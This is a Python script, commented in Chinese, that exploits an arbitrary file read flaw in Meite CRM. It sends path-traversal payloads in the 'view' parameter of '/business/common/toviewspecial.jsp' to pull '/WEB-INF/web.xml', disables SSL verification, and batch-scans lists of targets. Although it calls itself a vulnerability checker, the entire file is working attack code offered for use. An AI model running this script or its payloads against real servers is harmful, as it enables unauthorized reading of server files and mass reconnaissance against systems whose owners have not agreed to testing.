import requests
import argparse
import sys
import threading
from urllib.parse import urljoin

# 禁用SSL警告
requests.packages.urllib3.disable_warnings()


def check_vulnerability(url, timeout=10):
    """
    检测美特CRM任意文件读取漏洞
    返回: (状态码, 是否存在漏洞)
    """
    vuln_url = urljoin(url, '/business/common/toviewspecial.jsp')
    payloads = ['/WEB-INF/web.xml', '../WEB-INF/web.xml', '../../WEB-INF/web.xml']

    headers = {'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'}

    for payload in payloads:
        try:
            response = requests.get(
                vuln_url,
                params={'view': payload},
                headers=headers,
                timeout=timeout,
                verify=False
            )

            # 检测漏洞特征
            if response.status_code == 200:
                content = response.text
                if any(indicator in content for indicator in ['<web-app>', '<?xml', '<servlet>', 'web-app']):
                    return response.status_code, True

        except:
            continue

    return 0, False


def scan_target(target):
    """扫描单个目标"""
    try:
        if not target.startswith('http'):
            target = 'http://' + target

        status_code, is_vulnerable = check_vulnerability(target)

        if status_code > 0:
            status = "存在漏洞" if is_vulnerable else "安全"
            print(f"{target} -> 状态码:{status_code} -> {status}")
        else:
            print(f"{target} -> 请求失败")

    except Exception as e:
        print(f"{target} -> 检测异常: {str(e)}")


def main():
    parser = argparse.ArgumentParser(description='美特CRM漏洞检测')
    parser.add_argument('-u', '--url', help='单个目标URL')
    parser.add_argument('-f', '--file', help='批量检测文件')

    args = parser.parse_args()

    if not args.url and not args.file:
        print("使用方法: python script.py -u URL 或 -f FILE")
        sys.exit(1)

    # 单个目标检测
    if args.url:
        scan_target(args.url)

    # 批量检测
    if args.file:
        try:
            with open(args.file, 'r') as f:
                targets = [line.strip() for line in f if line.strip()]

            for target in targets:
                scan_target(target)

        except FileNotFoundError:
            print(f"文件不存在: {args.file}")


if __name__ == '__main__':
    main()